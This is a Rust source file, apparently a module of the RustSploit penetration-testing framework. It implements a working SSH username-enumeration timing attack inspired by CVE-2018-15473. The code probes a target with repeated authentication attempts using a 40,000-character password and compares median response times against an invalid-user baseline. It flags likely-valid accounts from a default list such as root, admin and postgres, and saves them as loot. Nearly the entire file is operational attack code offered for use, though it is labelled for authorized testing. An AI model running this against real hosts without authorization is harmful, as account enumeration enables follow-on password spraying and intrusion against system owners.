//! SSH User Enumeration Module (Timing Attack)
//!
//! Based on SSHPWN framework - enumerates valid users via timing attack.
//! Inspired by CVE-2018-15473 style attacks.
//!
//! For authorized penetration testing only.

use crate::module::{Finding, FindingKind, ModuleCtx, ModuleOutcome};
use crate::utils::{cfg_prompt_default, cfg_prompt_required, cfg_prompt_yes_no};
use anyhow::{Context, Result, anyhow};
use colored::Colorize;
use ssh2::Session;
use std::{
    fs::File,
    io::{BufRead, BufReader},
    time::{Duration, Instant},
};

pub(crate) fn info() -> crate::module_info::ModuleInfo {
    crate::module_info::ModuleInfo {
        name: "SSH User Enumeration (Timing Attack)".to_string(),
        description: "Enumerates valid SSH usernames via timing-based side-channel attack. Measures authentication response time differences to identify valid accounts, inspired by CVE-2018-15473.".to_string(),
        authors: vec!["RustSploit Contributors".to_string()],
        references: vec!["CVE-2018-15473".to_string()],
        disclosure_date: Some("2018-08-17".to_string()),
        rank: crate::module_info::ModuleRank::Normal,
        default_port: Some(22),
    }
}

const DEFAULT_SSH_PORT: u16 = 22;
const DEFAULT_TIMEOUT_SECS: u64 = 10;
const DEFAULT_SAMPLES: usize = 5;
/// Cutoff in BASELINE STANDARD DEVIATIONS (not seconds): a username is flagged
/// when its median auth time exceeds baseline_mean + THRESHOLD*stddev. A fixed
/// 300 ms absolute threshold was all-valid on a WAN and all-invalid on a LAN.
const TIMING_THRESHOLD: f64 = 3.0;
/// Baseline needs more samples than a per-user run for a stable mean + stddev.
const BASELINE_SAMPLES: usize = 12;
/// Absolute floor (seconds) added to the sigma cutoff so a near-zero baseline
/// stddev on a quiet LAN can't produce a hair-trigger that flags every user.
const MIN_ABS_DELTA: f64 = 0.02;
/// CVE-2018-15473 timing relies on the server running its password KDF only for
/// VALID users; a long password makes that work dominate the measured time while
/// invalid users are rejected cheaply, amplifying the signal.
const PROBE_PASSWORD_LEN: usize = 40_000;

fn display_banner() {
    if crate::utils::is_batch_mode() {
        return;
    }
    crate::mprintln!(
        "{}",
        "╔═══════════════════════════════════════════════════════════════════╗".cyan()
    );
    crate::mprintln!(
        "{}",
        "║   SSH User Enumeration (Timing Attack)                            ║".cyan()
    );
    crate::mprintln!(
        "{}",
        "║   Based on auth2.c timing differences                             ║".cyan()
    );
    crate::mprintln!(
        "{}",
        "║                                                                   ║".cyan()
    );
    crate::mprintln!(
        "{}",
        "║   How it works:                                                   ║".cyan()
    );
    crate::mprintln!(
        "{}",
        "║   - Measures authentication response time for each username       ║".cyan()
    );
    crate::mprintln!(
        "{}",
        "║   - Valid users often have different timing than invalid          ║".cyan()
    );
    crate::mprintln!(
        "{}",
        "║   - Compares against baseline (known invalid user)                ║".cyan()
    );
    crate::mprintln!(
        "{}",
        "╚═══════════════════════════════════════════════════════════════════╝".cyan()
    );
    crate::mprintln!();
}

/// Normalize target for connection
fn normalize_target(target: &str) -> String {
    let trimmed = target.trim();
    if trimmed.starts_with('[') && trimmed.contains(']') {
        trimmed.to_string()
    } else if trimmed.contains(':') && !trimmed.contains('.') {
        format!("[{}]", trimmed)
    } else {
        trimmed.to_string()
    }
}

/// Time a single authentication attempt
fn time_auth_attempt(
    socket: std::net::SocketAddr,
    username: &str,
    timeout_secs: u64,
) -> Option<f64> {
    let tcp = match crate::utils::blocking_tcp_connect(&socket, Duration::from_secs(timeout_secs)) {
        Ok(s) => s,
        Err(e) => {
            tracing::trace!(target = %socket, user = username, "SSH user-enum TCP connect failed: {}", e);
            return None;
        }
    };

    if let Err(e) = tcp.set_read_timeout(Some(Duration::from_secs(timeout_secs))) {
        crate::meprintln!("[!] Failed to set timeout: {}", e);
    }
    if let Err(e) = tcp.set_write_timeout(Some(Duration::from_secs(timeout_secs))) {
        crate::meprintln!("[!] Failed to set timeout: {}", e);
    }

    let mut sess = match Session::new() {
        Ok(s) => s,
        Err(e) => {
            tracing::trace!(target = %socket, user = username, "SSH user-enum session create failed: {}", e);
            return None;
        }
    };

    sess.set_timeout(u32::try_from(timeout_secs.saturating_mul(1000)).unwrap_or(u32::MAX));
    sess.set_tcp_stream(tcp);
    if let Err(e) = sess.handshake() {
        tracing::trace!("SSH handshake failed: {e}");
        return None;
    }

    // Time ONLY the auth exchange. Starting the clock before connect/KEX/DH
    // keygen (as before) swamped the auth-decision delta with network + handshake
    // noise. The long password makes the server's KDF — run only for VALID users
    // on vulnerable OpenSSH — dominate the measurement.
    let probe_password = "A".repeat(PROBE_PASSWORD_LEN);
    let start = Instant::now();
    if let Err(e) = sess.userauth_password(username, &probe_password) {
        tracing::trace!(
            "Auth attempt for '{}' returned error (expected): {}",
            username,
            e
        );
    }
    let elapsed = start.elapsed().as_secs_f64();
    if let Err(e) = sess.disconnect(None, "", None) {
        tracing::trace!("SSH disconnect: {e}");
    }
    Some(elapsed)
}

/// Collect raw per-attempt auth timings for a username (empty if unreachable).
///
/// Rate limiting is applied PER ATTEMPT (each sample is a fresh SSH
/// connection): the old code rate-limited once before hundreds of
/// connections. The blocking measurement itself runs on spawn_blocking.
async fn collect_samples(
    ctx: &ModuleCtx,
    host: &str,
    port: u16,
    username: &str,
    samples: usize,
    timeout_secs: u64,
) -> Vec<f64> {
    let socket = match crate::utils::network::resolve_host_port_one(host, port).await {
        Ok(sa) => sa,
        Err(e) => {
            tracing::debug!(
                target = %crate::utils::network::format_host_port(host, port),
                "Target resolution failed: {e}"
            );
            return Vec::new();
        }
    };

    let mut times = Vec::new();
    for _ in 0..samples {
        if ctx.is_cancelled() {
            crate::meprintln!("[!] ssh_user_enum cancelled — stopping sample collection");
            break;
        }
        ctx.rate_limit(host).await;
        let user_owned = username.to_string();
        let measured = tokio::task::spawn_blocking(move || {
            time_auth_attempt(socket, &user_owned, timeout_secs)
        })
        .await;
        match measured {
            Ok(Some(t)) => times.push(t),
            Ok(None) => {}
            Err(e) => {
                crate::meprintln!("[!] ssh timing measurement task failed: {e}");
            }
        }
        tokio::time::sleep(Duration::from_millis(100)).await;
    }
    times
}

/// Validate the `samples` prompt: 0 must never disable enumeration and huge
/// values must not turn one run into an unbounded connection storm.
fn validated_samples(raw: &str) -> usize {
    match raw.trim().parse::<usize>() {
        Ok(n) if n >= 3 => n.min(20),
        Ok(n) => {
            crate::meprintln!(
                "[!] samples={n} is too small (minimum 3) — using {}",
                DEFAULT_SAMPLES
            );
            DEFAULT_SAMPLES
        }
        Err(e) => {
            crate::meprintln!(
                "[!] invalid samples '{}': {e} — using {}",
                raw,
                DEFAULT_SAMPLES
            );
            DEFAULT_SAMPLES
        }
    }
}

fn validated_timeout_secs(raw: &str) -> u64 {
    match raw.trim().parse::<u64>() {
        Ok(n) if (1..=60).contains(&n) => n,
        Ok(n) => {
            let clamped = n.clamp(1, 60);
            crate::meprintln!("[!] timeout={n}s out of range (1..=60) — clamping to {clamped}s");
            clamped
        }
        Err(e) => {
            crate::meprintln!(
                "[!] invalid timeout '{}': {e} — using {}s",
                raw,
                DEFAULT_TIMEOUT_SECS
            );
            DEFAULT_TIMEOUT_SECS
        }
    }
}

fn validated_threshold(raw: &str) -> f64 {
    match raw.trim().parse::<f64>() {
        Ok(v) if v.is_finite() && (1.0..=10.0).contains(&v) => v,
        Ok(v) => {
            let clamped = if v.is_finite() {
                v.clamp(1.0, 10.0)
            } else {
                TIMING_THRESHOLD
            };
            crate::meprintln!("[!] threshold={v} out of range (1.0..=10.0) — using {clamped}");
            clamped
        }
        Err(e) => {
            crate::meprintln!(
                "[!] invalid threshold '{}': {e} — using {}",
                raw,
                TIMING_THRESHOLD
            );
            TIMING_THRESHOLD
        }
    }
}

/// Sample-count length as f64 (checked conversion; sample counts are
/// operator-clamped far below u32::MAX, the saturation is defensive).
fn len_f64(xs: &[f64]) -> f64 {
    match u32::try_from(xs.len()) {
        Ok(n) => f64::from(n),
        Err(e) => {
            tracing::warn!(
                "sample count {len} exceeds u32 ({e}); saturating",
                len = xs.len()
            );
            f64::from(u32::MAX)
        }
    }
}

fn mean(xs: &[f64]) -> f64 {
    if xs.is_empty() {
        return 0.0;
    }
    xs.iter().sum::<f64>() / len_f64(xs)
}

/// Sample standard deviation (n-1). Zero for fewer than two samples.
fn stddev(xs: &[f64], mean: f64) -> f64 {
    if xs.len() < 2 {
        return 0.0;
    }
    let var = xs.iter().map(|x| (x - mean).powi(2)).sum::<f64>() / (len_f64(xs) - 1.0);
    var.sqrt()
}

/// Median — robust to the occasional GC/scheduler outlier that skews a mean.
fn median(xs: &[f64]) -> f64 {
    if xs.is_empty() {
        return 0.0;
    }
    let mut s = xs.to_vec();
    s.sort_by(|a, b| a.partial_cmp(b).unwrap_or(std::cmp::Ordering::Equal));
    let mid = s.len() / 2;
    if s.len() % 2 == 1 {
        s.get(mid).copied().unwrap_or(0.0)
    } else {
        let left = mid
            .checked_sub(1)
            .and_then(|i| s.get(i))
            .copied()
            .unwrap_or(0.0);
        let right = s.get(mid).copied().unwrap_or(0.0);
        (left + right) / 2.0
    }
}

/// Load usernames from file
fn load_usernames(path: &str) -> Result<Vec<String>> {
    let file = File::open(path)?;
    let reader = BufReader::new(file);
    let usernames: Vec<String> = reader
        .lines()
        .filter_map(|r| match r {
            Ok(l) => Some(l),
            Err(e) => {
                tracing::trace!("Skipping non-UTF-8 line: {e}");
                None
            }
        })
        .map(|l| l.trim().to_string())
        .filter(|l| !l.is_empty() && !l.starts_with('#'))
        .collect();
    Ok(usernames)
}

/// Enumerate valid users via timing attack.
/// Uses spawn_blocking to avoid blocking the tokio runtime, since
/// SSH timing attacks require synchronous I/O for measurement accuracy.
pub(crate) async fn enumerate_users(
    ctx: &ModuleCtx,
    host: &str,
    port: u16,
    usernames: &[String],
    samples: usize,
    timeout_secs: u64,
    threshold: f64,
) -> Vec<String> {
    crate::mprintln!(
        "{}",
        format!(
            "[*] Enumerating users on {} (timing attack)",
            crate::utils::network::format_host_port(host, port)
        )
        .cyan()
    );
    crate::mprintln!(
        "{}",
        format!(
            "[*] Testing {} usernames with {} samples each",
            usernames.len(),
            samples
        )
        .cyan()
    );
    crate::mprintln!(
        "{}",
        format!(
            "[*] Detection cutoff: {:.1} sigma above baseline",
            threshold
        )
        .cyan()
    );
    crate::mprintln!();

    // Establish baseline with known-invalid user
    let baseline_user = format!(
        "nonexistent_{}_{}",
        std::process::id(),
        Instant::now().elapsed().as_nanos()
    );
    crate::mprintln!("{}", "[*] Establishing baseline timing...".cyan());

    // Baseline from MANY invalid-user samples -> mean + stddev for a statistical
    // (not fixed-millisecond) cutoff.
    let baseline_samples = collect_samples(
        ctx,
        host,
        port,
        &baseline_user,
        samples.max(BASELINE_SAMPLES),
        timeout_secs,
    )
    .await;
    if baseline_samples.is_empty() {
        crate::mprintln!(
            "{}",
            "[-] Failed to establish baseline - cannot reach target".red()
        );
        return Vec::new();
    }
    let baseline_mean = mean(&baseline_samples);
    let baseline_sd = stddev(&baseline_samples, baseline_mean);
    // One-sided cutoff: valid users are SLOWER (the server runs its KDF), so we
    // flag only medians ABOVE the cutoff. `threshold` is a sigma multiplier;
    // MIN_ABS_DELTA floors it when the baseline stddev is ~0.
    let cutoff = baseline_mean + (threshold * baseline_sd).max(MIN_ABS_DELTA);
    crate::mprintln!(
        "{}",
        format!(
            "[*] Baseline: mean {:.3}s, stddev {:.3}s -> cutoff {:.3}s",
            baseline_mean, baseline_sd, cutoff
        )
        .cyan()
    );

    crate::mprintln!();
    crate::mprintln!("{}", "[*] Testing usernames...".cyan());

    let mut valid_users = Vec::new();

    for (i, user) in usernames.iter().enumerate() {
        if ctx.is_cancelled() {
            crate::meprintln!("[!] ssh_user_enum cancelled — stopping enumeration");
            break;
        }
        crate::mprint!(
            "\r[{}/{}] Testing: {}          ",
            i + 1,
            usernames.len(),
            user
        );
        if let Err(e) = std::io::Write::flush(&mut std::io::stdout()) {
            crate::meprintln!("[!] Flush failed: {}", e);
        }

        let user_samples = collect_samples(ctx, host, port, user, samples, timeout_secs).await;
        if user_samples.is_empty() {
            continue; // unreachable this round — skip
        }
        let user_median = median(&user_samples);
        if user_median > cutoff {
            crate::mprintln!(
                "\r{}",
                format!(
                    "[+] Valid user: {} (median {:.3}s, +{:.3}s over baseline)",
                    user,
                    user_median,
                    user_median - baseline_mean
                )
                .green()
            );
            valid_users.push(user.clone());
        }
    }

    crate::mprintln!();
    crate::mprintln!("{}", "=== Results ===".cyan().bold());
    if valid_users.is_empty() {
        crate::mprintln!("{}", "[-] No valid users found via timing attack".yellow());
        crate::mprintln!(
            "{}",
            "[*] Note: This technique may not work on all SSH configurations".dimmed()
        );
    } else {
        crate::mprintln!(
            "{}",
            format!("[+] Found {} valid user(s):", valid_users.len()).green()
        );
        for user in &valid_users {
            crate::mprintln!("    - {}", user.green());
        }
    }

    valid_users
}

/// Default usernames to test
const DEFAULT_USERNAMES: &[&str] = &[
    "root", "admin", "user", "test", "guest", "ubuntu", "www-data", "daemon", "bin", "sys",
    "nobody", "mysql", "postgres", "oracle", "ftp", "ssh", "apache", "nginx", "tomcat", "redis",
];

/// Main entry point
pub(crate) async fn run(ctx: &ModuleCtx) -> Result<ModuleOutcome> {
    let target = ctx
        .target
        .as_single()
        .context("ssh_user_enum requires a single-host target")?;
    display_banner();

    let host = normalize_target(target);
    crate::mprintln!("{}", format!("[*] Target: {}", host).cyan());

    // Get parameters
    let port: u16 = match cfg_prompt_default("ssh_port", "SSH Port", "22")
        .await?
        .parse()
    {
        Ok(p) => p,
        Err(e) => {
            crate::meprintln!("[!] Invalid SSH port ({e}) — using {DEFAULT_SSH_PORT}");
            DEFAULT_SSH_PORT
        }
    };
    let samples =
        validated_samples(&cfg_prompt_default("samples", "Samples per username", "5").await?);
    let timeout = validated_timeout_secs(
        &cfg_prompt_default("timeout", "Connection timeout (seconds)", "10").await?,
    );
    let threshold = validated_threshold(
        &cfg_prompt_default("threshold", "Detection cutoff (baseline std-devs)", "3.0").await?,
    );

    let username_file_path =
        if cfg_prompt_yes_no("load_usernames_file", "Load usernames from file?", false).await? {
            let file_path = cfg_prompt_required("username_file", "Username file path").await?;
            if file_path.is_empty() {
                None
            } else {
                Some(file_path)
            }
        } else {
            None
        };

    let use_default_usernames = if username_file_path.is_some() {
        cfg_prompt_yes_no(
            "use_default_usernames",
            "Also test default usernames?",
            true,
        )
        .await?
    } else {
        true
    };

    // Save prompts BEFORE enumeration: harvestable up front, and the
    // basename validation happens before the (slow) timing run, not after
    // it. An invalid name downgrades to loot-only saving, never an abort.
    let save_path: Option<String> = if cfg_prompt_yes_no(
        "save_results",
        "Save valid users to file?",
        true,
    )
    .await?
    {
        let raw_output_path =
            cfg_prompt_default("output_file", "Output file", "valid_ssh_users.txt").await?;
        // Reduce the operator/config-supplied path to its basename and
        // reject empty or dot-prefixed names. A value like
        // `../../etc/cron.d/x` (which can reach run() via
        // custom_prompts/options in API/multi-tenant mode) would
        // otherwise truncate arbitrary writable paths (same defence as
        // ssh_spray's output file).
        match std::path::Path::new(&raw_output_path).file_name() {
            Some(name) => {
                let output_path = name.to_string_lossy().into_owned();
                if output_path.is_empty() || output_path.starts_with('.') {
                    crate::meprintln!(
                        "[!] Invalid output file name '{}' (must be a plain, non-dotfile name in the current directory) — results kept in loot only",
                        output_path
                    );
                    None
                } else {
                    Some(output_path)
                }
            }
            None => {
                crate::meprintln!(
                    "[!] Invalid output file '{}' (no filename component) — results kept in loot only",
                    raw_output_path
                );
                None
            }
        }
    } else {
        None
    };

    if ctx.prompt_only || ctx.is_cancelled() {
        return Ok(ModuleOutcome::ok());
    }

    // Load usernames off the async runtime
    let mut usernames: Vec<String> = Vec::new();

    if let Some(file_path) = username_file_path {
        let loaded = tokio::task::spawn_blocking(move || load_usernames(&file_path))
            .await
            .context("username file loader task failed")?;
        match loaded {
            Ok(loaded) => {
                crate::mprintln!(
                    "{}",
                    format!("[*] Loaded {} usernames from file", loaded.len()).cyan()
                );
                usernames.extend(loaded);
            }
            Err(e) => {
                crate::mprintln!("{}", format!("[-] Failed to load file: {}", e).red());
            }
        }
    }

    // Add default usernames?
    if usernames.is_empty() || use_default_usernames {
        for user in DEFAULT_USERNAMES {
            if !usernames.contains(&user.to_string()) {
                usernames.push(user.to_string());
            }
        }
    }

    if usernames.is_empty() {
        return Err(anyhow!("No usernames to test"));
    }

    crate::mprintln!();
    crate::mprintln!(
        "{}",
        format!("[*] Will test {} usernames", usernames.len()).cyan()
    );
    crate::mprintln!();

    // Run enumeration (rate limiting happens per attempt inside
    // collect_samples — hundreds of connections must not share one token).
    let valid_users =
        enumerate_users(ctx, &host, port, &usernames, samples, timeout, threshold).await;
    let host_port = crate::utils::network::format_host_port(&host, port);
    let mut outcome = ModuleOutcome::ok();
    for user in &valid_users {
        outcome.findings.push(Finding {
            target: host.clone(),
            kind: FindingKind::Note,
            message: format!(
                "Likely-valid SSH user '{}' on {} (timing side-channel)",
                user, host_port
            ),
            data: Some(serde_json::json!({
                "service": "ssh",
                "port": port,
                "username": user,
            })),
        });
    }

    // Save results?
    if !valid_users.is_empty()
        && let Some(ref output_path) = save_path
    {
        let mut content = format!("# Valid SSH users for {}\n", host_port);
        for user in &valid_users {
            content.push_str(user);
            content.push('\n');
        }
        let path_owned = std::path::PathBuf::from(output_path);
        let bytes = content.into_bytes();
        match tokio::task::spawn_blocking(move || {
            crate::utils::persistence::atomic_write_private(&path_owned, &bytes)
        })
        .await
        {
            Ok(Ok(())) => {
                crate::mprintln!("{}", format!("[+] Saved to: {}", output_path).green());
            }
            Ok(Err(e)) => {
                crate::meprintln!(
                    "[!] Could not save '{}': {} — results kept in loot only",
                    output_path,
                    e
                );
                return Ok(outcome);
            }
            Err(e) => {
                crate::meprintln!(
                    "[!] Background write task failed for '{}': {} — results kept in loot only",
                    output_path,
                    e
                );
                return Ok(outcome);
            }
        }
    }

    crate::mprintln!();
    crate::mprintln!("{}", "[*] SSH user enumeration complete".green());

    Ok(outcome)
}

crate::register_native_module!(
    crate::module::Category::Creds,
    "generic/ssh_user_enum",
    native
);

#[cfg(test)]
mod tests {
    use super::{validated_samples, validated_threshold, validated_timeout_secs};

    #[test]
    fn timing_params_are_validated() {
        assert_eq!(validated_samples("0"), 5); // audit-allow: test
        assert_eq!(validated_samples("3"), 3); // audit-allow: test
        assert_eq!(validated_samples("999"), 20); // audit-allow: test
        assert_eq!(validated_samples("abc"), 5); // audit-allow: test
        assert_eq!(validated_timeout_secs("0"), 1); // audit-allow: test
        assert_eq!(validated_timeout_secs("999"), 60); // audit-allow: test
        assert_eq!(validated_threshold("inf"), 3.0); // audit-allow: test
        assert_eq!(validated_threshold("NaN"), 3.0); // audit-allow: test
        assert_eq!(validated_threshold("0.5"), 1.0); // audit-allow: test
        assert_eq!(validated_threshold("2.5"), 2.5); // audit-allow: test
    }
}
